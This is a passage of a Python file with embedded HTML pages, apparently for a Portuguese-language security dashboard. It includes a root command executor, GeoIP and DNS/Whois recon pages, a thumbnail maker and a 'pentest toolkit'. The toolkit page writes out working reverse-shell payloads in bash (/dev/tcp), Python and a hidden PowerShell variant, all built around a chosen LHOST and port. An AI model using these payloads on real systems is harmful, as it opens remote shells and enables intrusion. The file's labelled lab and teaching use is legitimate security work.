    async function execRootCmd(){let cmd=document.getElementById('cmdInput').value.trim();if(!cmd){alert('Digite um comando!');return;}resultDiv.innerHTML='';log(`🔧 Executando: ${cmd}`,'info');try{let resp=await fetch('/sudo/exec',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({command:cmd})});let reader=resp.body.getReader();let decoder=new TextDecoder();while(true){let{done,value}=await reader.read();if(done)break;log(decoder.decode(value),'info');}}catch(e){log('❌ Erro: '+e.message,'error');}}
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# IP INFO (GeoIP)
# ------------------------------------------------------------
IPINFO_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.IPInfo — GeoIP Intelligence</title>
    <style>
        :root{--bg:#0a0010;--bg2:#0f0018;--card:#110020;--border:#6b00c8;--glow:#a855f7;--text:#d8b4fe;--accent:#c084fc;--error:#f87171}
        *{margin:0;padding:0;box-sizing:border-box}
        body{background:var(--bg);color:var(--text);font-family:monospace;padding:20px}
        .container{max-width:900px;margin:0 auto}
        h1{text-align:center;margin-bottom:24px;text-shadow:0 0 6px var(--glow)}
        .card{background:var(--card);border:1px solid var(--border);border-radius:24px;padding:20px;margin-bottom:20px}
        .info-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(280px,1fr));gap:16px;margin:20px 0}
        .info-item{background:var(--bg2);border-left:3px solid var(--glow);padding:12px 16px;border-radius:12px}
        .info-label{font-size:0.7rem;color:#7c3aed88}
        .info-value{font-size:1rem;font-weight:bold}
        .search-area{display:flex;gap:12px;margin-bottom:20px;flex-wrap:wrap}
        input{flex:3;background:transparent;border:1px solid var(--border);color:var(--text);padding:12px 16px;border-radius:40px;font-family:monospace}
        button{background:#6b00c820;border:1px solid var(--border);color:var(--text);padding:6px 20px;border-radius:40px;cursor:pointer}
        button:hover{background:#6b00c860;box-shadow:0 0 12px var(--glow)}
        .loading{text-align:center;padding:20px;color:var(--accent)}
        .error{color:var(--error);text-align:center;padding:20px}
        .back-link{display:inline-block;margin-top:20px;color:var(--accent);text-decoration:none}
    </style>
</head>
<body>
<div class="container">
    <h1>🌐 PS.IPInfo — GeoIP Intelligence</h1>
    <div class="card"><h3>🖥️ Seu IP Público</h3><div id="myip-info" class="loading">Carregando...</div></div>
    <div class="card"><h3>🔍 Consultar outro IP</h3><div class="search-area"><input type="text" id="queryIp" placeholder="Digite um IP (ex: 8.8.8.8) ou domínio"><button onclick="lookupIp()">Consultar</button></div><div id="lookup-result" style="display:none"><h4>📡 Resultado da consulta</h4><div id="lookup-info" class="info-grid"></div></div><div id="lookup-error" style="display:none" class="error"></div></div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    async function fetchIpInfo(ip=null){let url='/api/ipinfo';if(ip)url+='?ip='+encodeURIComponent(ip);let resp=await fetch(url);return await resp.json();}
    function renderInfo(data,containerId){let container=document.getElementById(containerId);container.innerHTML='';let fields=[{label:'🌍 IP',value:data.query},{label:'🏁 País',value:`${data.country} (${data.countryCode})`},{label:'📍 Região',value:data.regionName},{label:'🏙️ Cidade',value:data.city},{label:'📡 ISP',value:data.isp},{label:'🏢 Organização',value:data.org},{label:'🗺️ Coordenadas',value:`${data.lat}, ${data.lon}`},{label:'⏱️ Timezone',value:data.timezone},{label:'🔌 Asn',value:data.as}];fields.forEach(f=>{let div=document.createElement('div');div.className='info-item';div.innerHTML=`<div class="info-label">${f.label}</div><div class="info-value">${f.value||'N/A'}</div>`;container.appendChild(div);});}
    async function loadMyIp(){let container=document.getElementById('myip-info');container.innerHTML='<div class="loading">Carregando...</div>';try{let data=await fetchIpInfo();if(data.error)throw new Error(data.error);renderInfo(data,'myip-info');}catch(err){container.innerHTML=`<div class="error">❌ ${err.message}</div>`;}}
    async function lookupIp(){let ip=document.getElementById('queryIp').value.trim();if(!ip){alert('Digite um IP ou domínio');return;}let resultDiv=document.getElementById('lookup-result');let errorDiv=document.getElementById('lookup-error');resultDiv.style.display='none';errorDiv.style.display='none';let infoContainer=document.getElementById('lookup-info');infoContainer.innerHTML='<div class="loading">Consultando...</div>';resultDiv.style.display='block';try{let data=await fetchIpInfo(ip);if(data.error)throw new Error(data.error);renderInfo(data,'lookup-info');}catch(err){errorDiv.innerText=err.message;errorDiv.style.display='block';resultDiv.style.display='none';}}
    loadMyIp();
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# PENTEST TOOLKIT (Phish, Payload, Headers, Metadata)
# ------------------------------------------------------------
PENTEST_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.Pentest — Toolkit Educacional</title>
    <link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap" rel="stylesheet">
    <style>
        :root{--bg:#0a0010;--bg2:#0f0018;--card:#110020;--border:#6b00c8;--glow:#a855f7;--text:#d8b4fe;--accent:#c084fc;--success:#4ade80;--error:#f87171;--warning:#fbbf24}
        *{margin:0;padding:0;box-sizing:border-box}
        body{background:var(--bg);color:var(--text);font-family:monospace;padding:20px}
        .container{max-width:900px;margin:0 auto}
        h1{text-align:center;margin-bottom:24px;text-shadow:0 0 6px var(--glow)}
        .card{background:var(--card);border:1px solid var(--border);border-radius:24px;padding:20px;margin-bottom:20px}
        .btn-group{display:flex;gap:12px;flex-wrap:wrap;margin:16px 0}
        button{background:#6b00c820;border:1px solid var(--border);color:var(--text);padding:8px 16px;border-radius:40px;cursor:pointer}
        button:hover{background:#6b00c860;box-shadow:0 0 8px var(--glow)}
        .btn-primary{background:#3b0060;border-color:var(--glow)}
        .btn-warning{border-color:var(--warning);color:var(--warning)}
        input,textarea{background:transparent;border:1px solid var(--border);color:var(--text);padding:8px 12px;border-radius:40px;width:100%;margin:8px 0}
        .console{background:#00000066;border:1px solid var(--border);border-radius:16px;padding:12px;max-height:200px;overflow-y:auto;font-size:0.7rem;white-space:pre-wrap;margin-top:16px}
        .back-link{display:inline-block;margin-top:20px;color:var(--accent);text-decoration:none}
    </style>
</head>
<body>
<div class="container">
    <h1>💣 PS.Pentest — Ferramentas Educacionais</h1>
    <div class="card"><h2>🎣 Phishing Simulator</h2><p style="font-size:0.8rem">⚠️ APENAS PARA TESTES EM AMBIENTE CONTROLADO</p><input type="text" id="phishUrl" placeholder="URL falsa"><input type="text" id="phishCreds" placeholder="Credenciais"><button class="btn-primary" onclick="simulatePhish()">📡 SIMULAR CAPTURA</button><div class="console" id="phishLog">Log de simulação aparecerá aqui...</div></div>
    <div class="card"><h2>💣 Gerador de Payload Reverso</h2><div class="btn-group"><input type="text" id="payloadIP" placeholder="LHOST" style="flex:2"><input type="number" id="payloadPort" value="4444" placeholder="LPORT" style="width:100px"></div><div class="btn-group"><button onclick="generatePayload('bash')">🔧 GERAR BASH</button><button onclick="generatePayload('python')">🐍 GERAR PYTHON</button><button onclick="generatePayload('powershell')">🪟 POWERSHELL</button></div><div class="console" id="payloadOutput">Payload aparecerá aqui (copie com cuidado).</div></div>
    <div class="card"><h2>🔍 Verificador de Headers (Simulado)</h2><input type="text" id="headersUrl" placeholder="URL"><button class="btn-warning" onclick="runHeadersCheck()">🔎 VERIFICAR HEADERS</button><div class="console" id="headersResult">Resultado aparecerá aqui...</div></div>
    <div class="card"><h2>🖼️ Remover Metadados de Imagem</h2><button class="btn-primary" onclick="stripImageMetadata()">📤 SELECIONAR IMAGEM</button><div class="console" id="metadataLog">Aguardando imagem...</div></div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    function log(containerId,msg,type){let div=document.getElementById(containerId);let line=document.createElement('div');let colors={info:'#d8b4fe',success:'#4ade80',error:'#f87171',warning:'#fbbf24'};line.style.color=colors[type]||'#d8b4fe';line.innerText=`[${new Date().toLocaleTimeString()}] ${msg}`;div.appendChild(line);div.scrollTop=div.scrollHeight;}
    function simulatePhish(){let url=document.getElementById('phishUrl').value.trim();let creds=document.getElementById('phishCreds').value.trim();let now=new Date().toLocaleString();let entry=`🎣 SIMULAÇÃO DE PHISHING\nURL: ${url||'(não informada)'}\nCREDENCIAIS: ${creds||'(nenhuma)'}\n---\n`;document.getElementById('phishLog').innerHTML=`[${now}] ${entry}<br>`+document.getElementById('phishLog').innerHTML;log('phishLog','Simulação registrada','success');document.getElementById('phishUrl').value='';document.getElementById('phishCreds').value='';}
    function generatePayload(type){let ip=document.getElementById('payloadIP').value.trim();let port=document.getElementById('payloadPort').value.trim();if(!ip||!port){alert('Preencha LHOST e LPORT');return;}let payload='';if(type==='bash')payload=`bash -i >& /dev/tcp/${ip}/${port} 0>&1`;else if(type==='python')payload=`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'`;else if(type==='powershell')payload=`powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('${ip}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`;document.getElementById('payloadOutput').innerHTML=payload;log('payloadOutput',`Payload ${type} gerado`,'success');log('payloadOutput','⚠️ Use apenas em laboratório autorizado','warning');}
    function runHeadersCheck(){let url=document.getElementById('headersUrl').value.trim();if(!url){alert('Digite uma URL');return;}log('headersResult',`📡 Verificando ${url}...`,'info');setTimeout(()=>{log('headersResult','X-Frame-Options: MISSING\nContent-Security-Policy: NOT IMPLEMENTED\nStrict-Transport-Security: MISSING\nX-Content-Type-Options: MISSING','warning');log('headersResult','❗ Em um cenário real, esses headers faltantes indicam vulnerabilidades potenciais.','error');},800);}
    function stripImageMetadata(){const input=document.createElement('input');input.type='file';input.accept='image/jpeg,image/png,image/gif,image/webp';input.onchange=async(e)=>{const file=e.target.files[0];if(!file)return;log('metadataLog',`Carregando ${file.name}...`,'info');const img=new Image();const url=URL.createObjectURL(file);img.onload=()=>{const canvas=document.createElement('canvas');canvas.width=img.width;canvas.height=img.height;const ctx=canvas.getContext('2d');ctx.drawImage(img,0,0);let mime=file.type;if(!['image/jpeg','image/png','image/webp'].includes(mime))mime='image/png';canvas.toBlob((blob)=>{const cleanedName='cleaned_'+file.name;const a=document.createElement('a');a.href=URL.createObjectURL(blob);a.download=cleanedName;a.click();log('metadataLog',`✅ Imagem limpa baixada: ${cleanedName} (${Math.round(blob.size/1024)} KB)`,'success');log('metadataLog',`📏 Dimensões: ${img.width}x${img.height}`,'info');URL.revokeObjectURL(url);},mime);};img.src=url;};input.click();}
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# PS.THUMBNAILS – CRIADOR DE THUMBNAILS
# ------------------------------------------------------------
THUMBNAILS_HTML = r"""
<!DOCTYPE html>
<html lang="pt-BR">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=yes">
<title>ps.editor - v2.0 | HD</title>
<link href="https://fonts.googleapis.com/css2?family=Bebas+Neue&family=Barlow+Condensed:wght@700;900&family=Share+Tech+Mono&display=swap" rel="stylesheet">
<style>
  :root { --main: #7B2FBE; --acc: #9D4EDD; --green: #39ff14; --bg: #05050f; }
  .theme-purple { --main: #7B2FBE; --acc: #9D4EDD; --green: #39ff14; }
  .theme-green { --main: #008f11; --acc: #00ff41; --green: #00ff41; }
  .theme-red { --main: #8b0000; --acc: #ff0000; --green: #ff4d4d; }
  .theme-blue { --main: #003366; --acc: #0077ff; --green: #00f2ff; }
  * { margin: 0; padding: 0; box-sizing: border-box; }
  body {
    background: #0a0a0a;
    font-family: 'Barlow Condensed', sans-serif;
    padding: 20px;
    color: white;
    min-height: 100vh;
    position: relative;
  }
  body::before {
    content: '';
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background-image: linear-gradient(rgba(123,47,190,0.08) 1px, transparent 1px), linear-gradient(90deg, rgba(123,47,190,0.08) 1px, transparent 1px);
    background-size: 40px 40px;
    pointer-events: none;
    z-index: 0;
  }
  .app-container {
    display: flex;
    flex-direction: column;
    align-items: center;
    gap: 30px;
    max-width: 1500px;
    margin: 0 auto;
    position: relative;
    z-index: 2;
  }
  .controls {
    background: rgba(21,21,37,0.85);
    backdrop-filter: blur(4px);
    border: 2px solid var(--main);
    border-radius: 16px;
    padding: 25px;
    width: 720px;
    max-width: 100%;
  }
  .controls h2 { font-family: 'Bebas Neue'; color: var(--main); font-size: 42px; text-align: center; }
  .theme-selector { display: flex; gap: 20px; justify-content: center; margin: 20px 0; }
  .t-btn { width: 45px; height: 45px; border-radius: 50%; cursor: pointer; border: 2px solid rgba(255,255,255,0.3); }
  .grid { display: grid; grid-template-columns: 1fr 1fr; gap: 15px; }
  .full { grid-column: span 2; }
  label { font-size: 11px; color: #aaa; text-transform: uppercase; }
  input { width: 100%; background: #0a0a15; border: 1px solid #333; border-radius: 6px; padding: 10px; color: white; border-left: 4px solid var(--main); }
  .btn-save { width: 100%; margin-top: 20px; padding: 18px; background: var(--main); color: white; border: none; border-radius: 8px; font-family: 'Bebas Neue'; font-size: 28px; cursor: pointer; }
  .wrapper { position: relative; width: 720px; height: 1280px; flex-shrink: 0; }
  #thumbnail {
    width: 720px;
    height: 1280px;
    background: var(--bg);
    position: relative;
    overflow: hidden;
    border: 1px solid #444;
  }
  .hacker-asset { position: absolute; top: -20px; right: -30px; width: 600px; z-index: 2; opacity: 0.6; filter: drop-shadow(0 0 20px var(--main)); pointer-events: none; }
  .hacker-asset img { width: 100%; }
  .scanline { position: absolute; width: 100%; height: 3px; background: rgba(255,255,255,0.05); z-index: 5; animation: move 10s linear infinite; }
  @keyframes move { 0% { top: 0; } 100% { top: 100%; } }
  #thumbnail::before { content: ''; position: absolute; inset: 0; background-image: radial-gradient(var(--main) 1px, transparent 1px); background-size: 30px 30px; opacity: 0.1; z-index: 1; }
  .header-main { position: absolute; top: 35px; left: 35px; z-index: 10; font-size: 38px; font-family: 'Bebas Neue'; }
  .tag-tr { position: absolute; top: 35px; right: 35px; border: 2px solid var(--acc); padding: 6px 18px; font-family: monospace; font-size: 18px; color: var(--acc); background: rgba(0,0,0,0.8); border-radius: 20px; }
  .title-block { position: absolute; top: 100px; left: 35px; right: 35px; z-index: 10; }
  .label-peek { display: inline-block; background: var(--main); padding: 6px 20px; font-size: 18px; font-weight: 900; clip-path: polygon(0 0, 100% 0, 92% 100%, 0% 100%); }
  .t-l1, .t-l2, .t-l3 { font-family: 'Bebas Neue'; line-height: 0.85; display: block; }
  .t-l1 { font-size: 105px; }
  .t-l2 { font-size: 145px; color: var(--acc); }
  .t-l3 { font-size: 82px; }
  .sub-green { display: inline-block; margin-top: 25px; background: #000; color: var(--green); padding: 12px 25px; font-size: 22px; font-weight: 900; border-left: 6px solid var(--green); text-transform: uppercase; }
  .badges { position: absolute; top: 530px; left: 35px; display: flex; gap: 15px; z-index: 10; }
  .b-tag { background: #000; border: 2px solid var(--acc); padding: 8px 20px; font-size: 18px; font-weight: 900; color: var(--green); border-radius: 30px; }
  .terminal { position: absolute; top: 590px; right: 25px; width: 380px; height: 270px; background: rgba(2,2,8,0.98); border: 2px solid var(--main); border-radius: 12px; z-index: 10; padding: 18px; font-family: monospace; font-size: 16px; }
  .term-h { color: var(--acc); display: flex; justify-content: space-between; margin-bottom: 12px; }
  .bullets { position: absolute; top: 640px; left: 35px; z-index: 10; width: 300px; }
  .bullet { background: rgba(0,0,0,0.85); border-left: 6px solid var(--acc); padding: 12px 18px; margin-bottom: 15px; font-size: 18px; font-weight: 900; border-radius: 0 8px 8px 0; }
  .footer { position: absolute; bottom: 0; width: 100%; height: 200px; background: linear-gradient(to top, #000 60%, transparent); z-index: 10; display: flex; flex-direction: column; align-items: center; justify-content: center; }
  .f-line { width: 85%; height: 3px; background: linear-gradient(90deg, transparent, var(--main), transparent); margin-bottom: 25px; }
  .f-warn { font-size: 16px; color: #ccc; letter-spacing: 5px; margin-bottom: 12px; }
  .f-cta { font-family: 'Bebas Neue'; font-size: 48px; color: white; }
  .f-cta span { color: var(--main); font-size: 54px; }
  @media (max-width: 739px) { body { overflow-x: auto; } .app-container { min-width: 720px; } }
  @media (min-width: 1500px) { .app-container { flex-direction: row; align-items: stretch; } .controls { height: 1280px; } }
</style>
</head>
<body class="theme-purple">
<div class="app-container">
  <div class="controls">
    <h2>🎛️ ps.editor</h2>
    <div class="theme-selector">
      <div class="t-btn" style="background:#7B2FBE" onclick="setTheme('theme-purple')"></div>
      <div class="t-btn" style="background:#00ff41" onclick="setTheme('theme-green')"></div>
      <div class="t-btn" style="background:#ff0000" onclick="setTheme('theme-red')"></div>
      <div class="t-btn" style="background:#0077ff" onclick="setTheme('theme-blue')"></div>
    </div>
    <div class="grid">
      <div class="group full"><label>URL Imagem Demo</label><input type="text" id="i-png" value="https://upload.wikimedia.org/wikipedia/commons/6/6a/PNG_Test.png" oninput="up()"></div>
      <div class="group"><label>Logo Parte 1</label><input type="text" id="i-l1" value="PEEK" oninput="up()"></div>
      <div class="group"><label>Logo Parte 2</label><input type="text" id="i-l2" value="SECURITY" oninput="up()"></div>
      <div class="group"><label>Tag Superior Dir.</label><input type="text" id="i-tr" value=">_ TERMUX" oninput="up()"></div>
      <div class="group"><label>Etiqueta Título</label><input type="text" id="i-et" value="🔧 CRIADO POR PEEK" oninput="up()"></div>
      <div class="group"><label>Título Linha 1</label><input type="text" id="i-t1" value="SCRIPT" oninput="up()"></div>
      <div class="group"><label>Título Linha 2</label><input type="text" id="i-t2" value="NMAP" oninput="up()"></div>
      <div class="group full"><label>Título Linha 3</label><input type="text" id="i-t3" value="NO TERMUX!" oninput="up()"></div>
      <div class="group full"><label>Subtítulo Impacto</label><input type="text" id="i-sub" value="AUTOMATIZE SEUS SCANS EM UM CLIQUE!" oninput="up()"></div>
      <div class="group"><label>Badge 1</label><input type="text" id="i-bg1" value="🤖 ANDROID" oninput="up()"></div>
      <div class="group"><label>Badge 2</label><input type="text" id="i-bg2" value="🐧 LINUX" oninput="up()"></div>
      <div class="group"><label>Terminal Header</label><input type="text" id="i-th" value="PEEK-SHELL" oninput="up()"></div>
      <div class="group"><label>Terminal Comando</label><input type="text" id="i-tc" value="$ bash nmap_peek.sh" oninput="up()"></div>
      <div class="group"><label>Terminal Log 1</label><input type="text" id="i-tl1" value="[SYSTEM] Initializing..." oninput="up()"></div>
      <div class="group"><label>Terminal Log 2</label><input type="text" id="i-tl2" value="> Target: 192.168.1.1" oninput="up()"></div>
      <div class="group full"><label>Terminal Status</label><input type="text" id="i-ts" value="[+] Vulnerability Found!" oninput="up()"></div>
      <div class="group"><label>Bullet 1</label><input type="text" id="i-b1" value="⚡ SCRIPT PERSONALIZADO" oninput="up()"></div>
      <div class="group"><label>Bullet 2</label><input type="text" id="i-b2" value="🔍 SCANS AUTOMÁTICOS" oninput="up()"></div>
      <div class="group"><label>Bullet 3</label><input type="text" id="i-b3" value="🛡️ DETECÇÃO DE VULNS" oninput="up()"></div>
      <div class="group"><label>Bullet 4</label><input type="text" id="i-b4" value="📱 100% NO CELULAR" oninput="up()"></div>
      <div class="group full"><label>Aviso Rodapé</label><input type="text" id="i-fw" value="— USO ÉTICO E PROFISSIONAL —" oninput="up()"></div>
      <div class="group full"><label>CTA Rodapé</label><input type="text" id="i-fc" value="BAIXE NA COMUNIDADE!" oninput="up()"></div>
    </div>
    <button class="btn-save" onclick="save()">BAIXAR THUMBNAIL (PNG) - 9:16 HD</button>
  </div>
  <div class="wrapper">
    <div id="thumbnail">
      <div class="hacker-asset"><img id="o-png" src="https://upload.wikimedia.org/wikipedia/commons/6/6a/PNG_Test.png" crossorigin="anonymous"></div>
      <div class="scanline"></div>
      <div class="header-main"><span id="o-l1">PEEK</span><span id="o-l2" style="color:var(--acc)">SECURITY</span></div>
      <div class="tag-tr" id="o-tr">>_ TERMUX</div>
      <div class="title-block">
        <div class="label-peek" id="o-et">🔧 CRIADO POR PEEK</div>
        <span class="t-l1" id="o-t1">SCRIPT</span>
        <span class="t-l2" id="o-t2">NMAP</span>
        <span class="t-l3" id="o-t3">NO TERMUX!</span>
        <div class="sub-green" id="o-sub">AUTOMATIZE SEUS SCANS EM UM CLIQUE!</div>
      </div>
      <div class="badges"><div class="b-tag" id="o-bg1">🤖 ANDROID</div><div class="b-tag" id="o-bg2">🐧 LINUX</div></div>
      <div class="terminal">
        <div class="term-h"><span id="o-th">PEEK-SHELL</span><span>● ● ●</span></div>
        <div style="color:var(--green);" id="o-tc">$ bash nmap_peek.sh</div>
        <div style="color:#777; font-size:12px;" id="o-tl1">[SYSTEM] Initializing...</div>
        <div style="color:#ccc;" id="o-tl2">> Target: 192.168.1.1</div>
        <div style="color:var(--acc); font-weight:bold;" id="o-ts">[+] Vulnerability Found!</div>
        <div style="color:var(--green); border-top:1px solid #333; margin-top:8px; padding-top:6px;">[DONE] _</div>
      </div>
      <div class="bullets">
        <div class="bullet" id="o-b1">⚡ SCRIPT PERSONALIZADO</div>
        <div class="bullet" id="o-b2">🔍 SCANS AUTOMÁTICOS</div>
        <div class="bullet" id="o-b3">🛡️ DETECÇÃO DE VULNS</div>
        <div class="bullet" id="o-b4">📱 100% NO CELULAR</div>
      </div>
      <div class="footer">
        <div class="f-line"></div>
        <div class="f-warn" id="o-fw">— USO ÉTICO E PROFISSIONAL —</div>
        <div class="f-cta" id="o-fc">BAIXE NA <span>COMUNIDADE!</span></div>
      </div>
    </div>
  </div>
</div>
<script src="https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js"></script>
<script>
  function setTheme(t) { document.body.className = t; up(); }
  function up() {
    document.getElementById('o-png').src = document.getElementById('i-png').value;
    const map = {'l1':'l1','l2':'l2','tr':'tr','et':'et','t1':'t1','t2':'t2','t3':'t3','sub':'sub','bg1':'bg1','bg2':'bg2','th':'th','tc':'tc','tl1':'tl1','tl2':'tl2','ts':'ts','b1':'b1','b2':'b2','b3':'b3','b4':'b4','fw':'fw'};
    for(let i in map) document.getElementById('o-'+map[i]).textContent = document.getElementById('i-'+i).value;
    let fc = document.getElementById('i-fc').value;
    document.getElementById('o-fc').innerHTML = fc.includes('COMUNIDADE!') ? fc.replace('COMUNIDADE!', '<span>COMUNIDADE!</span>') : fc;
  }
  async function save() {
    const canvas = await html2canvas(document.getElementById('thumbnail'), { scale: 2, useCORS: true });
    const link = document.createElement('a');
    link.download = 'ps-thumbnail-tiktok.png';
    link.href = canvas.toDataURL();
    link.click();
  }
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# DNS / WHOIS LOOKUP
# ------------------------------------------------------------
DNS_WHOIS_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.DNS — DNS & Whois Recon</title>
    <link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap" rel="stylesheet">
    <style>
        :root{--bg:#0a0010;--bg2:#0f0018;--card:#110020;--border:#6b00c8;--glow:#a855f7;--text:#d8b4fe;--accent:#c084fc;--success:#4ade80;--error:#f87171}
        *{margin:0;padding:0;box-sizing:border-box}
        body{background:var(--bg);background-image:radial-gradient(rgba(168,85,247,0.07) 1px,transparent 1px);background-size:40px 40px;color:var(--text);font-family:'Share Tech Mono','Courier New',monospace;min-height:100vh;padding:1rem}
        .terminal-bar{display:flex;justify-content:space-between;align-items:baseline;padding:0.5rem 0 1rem;border-bottom:1px solid var(--border);margin-bottom:1.5rem;font-size:0.85rem;flex-wrap:wrap;gap:.5rem}
        .container{max-width:780px;margin:0 auto}
        h2{color:var(--accent);font-size:1rem;margin-bottom:1rem;letter-spacing:2px}
        .card{background:var(--card);border:1px solid var(--border);border-radius:16px;padding:1.2rem;margin-bottom:1.2rem}
        .input-row{display:flex;gap:.6rem;flex-wrap:wrap;margin-bottom:.8rem}
        input[type=text]{flex:1;min-width:180px;background:transparent;border:1px solid var(--border);color:var(--text);padding:10px 16px;border-radius:40px;font-family:'Share Tech Mono',monospace;font-size:.9rem;outline:none}
        input[type=text]:focus{border-color:var(--glow);box-shadow:0 0 8px #a855f740}
        .btn{background:#6b00c820;border:1px solid var(--border);color:var(--text);padding:10px 22px;border-radius:40px;cursor:pointer;font-family:'Share Tech Mono',monospace;font-size:.85rem;transition:all .2s}
        .btn:hover{background:#6b00c860;box-shadow:0 0 12px var(--glow)}
        .btn:disabled{opacity:.4;cursor:not-allowed}
        .tabs{display:flex;gap:.5rem;flex-wrap:wrap;margin-bottom:1rem}
        .tab{background:transparent;border:1px solid var(--border);color:#7c3aed;padding:6px 16px;border-radius:40px;cursor:pointer;font-family:'Share Tech Mono',monospace;font-size:.75rem;transition:all .2s}
        .tab.active,.tab:hover{border-color:var(--glow);color:var(--text);background:#6b00c820}
        .output{background:var(--bg2);border:1px solid #6b00c840;border-radius:12px;padding:1rem;min-height:60px;font-size:.82rem;line-height:1.7;white-space:pre-wrap;word-break:break-all}
        .record-block{margin-bottom:.8rem}
        .record-type{color:var(--glow);font-size:.7rem;letter-spacing:2px;margin-bottom:.3rem}
        .record-val{color:var(--success);padding-left:.8rem;font-size:.85rem}
        .whois-field{display:flex;gap:.5rem;margin-bottom:.4rem;flex-wrap:wrap}
        .wf-label{color:#7c3aed88;min-width:160px;font-size:.75rem}
        .wf-value{color:var(--text);font-size:.82rem;word-break:break-word}
        .loading{color:var(--accent);animation:blink 1s infinite}
        @keyframes blink{0%,100%{opacity:1}50%{opacity:.3}}
        .back-link{display:inline-block;margin-top:1rem;color:var(--accent);text-decoration:none;font-size:.85rem}
        .tip{font-size:.7rem;color:#7c3aed88;margin-top:.5rem}
    </style>
</head>
<body>
<div class="container">
    <div class="terminal-bar">
        <div style="color:#a855f7;font-weight:bold">┌─[<span style="color:#c084fc">peek@security</span>:<span style="color:#6b00c8">~</span>]$ <span style="color:#c084fc">./dns-whois --recon</span></div>
        <div style="color:#6b00c880;font-size:.75rem" id="clock"></div>
    </div>
    <div class="card">
        <h2>🌍 DNS & WHOIS RECON</h2>
        <div class="input-row">
            <input type="text" id="targetInput" placeholder="domínio ou IP (ex: google.com)" autocomplete="off" autocapitalize="off" spellcheck="false"/>
            <button class="btn" onclick="runAll()" id="btnRun">⚡ Analisar</button>
        </div>
        <div class="tabs">
            <button class="tab active" onclick="showTab('dns',this)">DNS Records</button>
            <button class="tab" onclick="showTab('whois',this)">Whois</button>
            <button class="tab" onclick="showTab('reverse',this)">Reverse DNS</button>
        </div>
        <p class="tip">💡 Use apenas em domínios que você tem permissão para consultar.</p>
    </div>
    <div class="card" id="panel-dns">
        <h2>📡 DNS RECORDS</h2>
        <div id="dns-output" class="output" style="color:#7c3aed88">— aguardando consulta —</div>
    </div>
    <div class="card" id="panel-whois" style="display:none">
        <h2>📋 WHOIS</h2>
        <div id="whois-output" class="output" style="color:#7c3aed88">— aguardando consulta —</div>
    </div>
    <div class="card" id="panel-reverse" style="display:none">
        <h2>🔄 REVERSE DNS</h2>
        <div id="reverse-output" class="output" style="color:#7c3aed88">— aguardando consulta —</div>
    </div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    setInterval(()=>{document.getElementById('clock').innerText=new Date().toLocaleTimeString('pt-BR')},1000);
    let activeTab='dns';
    function showTab(name,el){activeTab=name;['dns','whois','reverse'].forEach(t=>{document.getElementById('panel-'+t).style.display=t===name?'block':'none';});document.querySelectorAll('.tab').forEach(b=>b.classList.remove('active'));el.classList.add('active');}
    function renderDns(data){const out=document.getElementById('dns-output');if(data.error){out.innerHTML=`<span style="color:var(--error)">❌ ${data.error}</span>`;return;}let html='';['A','AAAA','MX','NS','TXT','CNAME','SOA'].forEach(t=>{if(data[t]&&data[t].length>0){html+=`<div class="record-block"><div class="record-type">${t}</div>`;data[t].forEach(v=>{html+=`<div class="record-val">→ ${v}</div>`;});html+=`</div>`;}});out.innerHTML=html||'<span style="color:#7c3aed88">Nenhum registro encontrado.</span>';}
    function renderWhois(data){const out=document.getElementById('whois-output');if(data.error){out.innerHTML=`<span style="color:var(--error)">❌ ${data.error}</span>`;return;}const fields=[['🏷️ Domínio',data.domain_name],['🏢 Registrador',data.registrar],['📅 Criado em',data.creation_date],['📅 Expira em',data.expiration_date],['📅 Atualizado',data.updated_date],['🌍 País',data.country],['📧 Emails',data.emails],['🔒 DNSSEC',data.dnssec],['📡 Nameservers',data.name_servers],['ℹ️ Status',data.status]];let html='';fields.forEach(([label,val])=>{if(!val)return;const display=Array.isArray(val)?val.join('<br>'):val;html+=`<div class="whois-field"><span class="wf-label">${label}</span><span class="wf-value">${display}</span></div>`;});out.innerHTML=html||'<span style="color:#7c3aed88">Sem dados.</span>';}
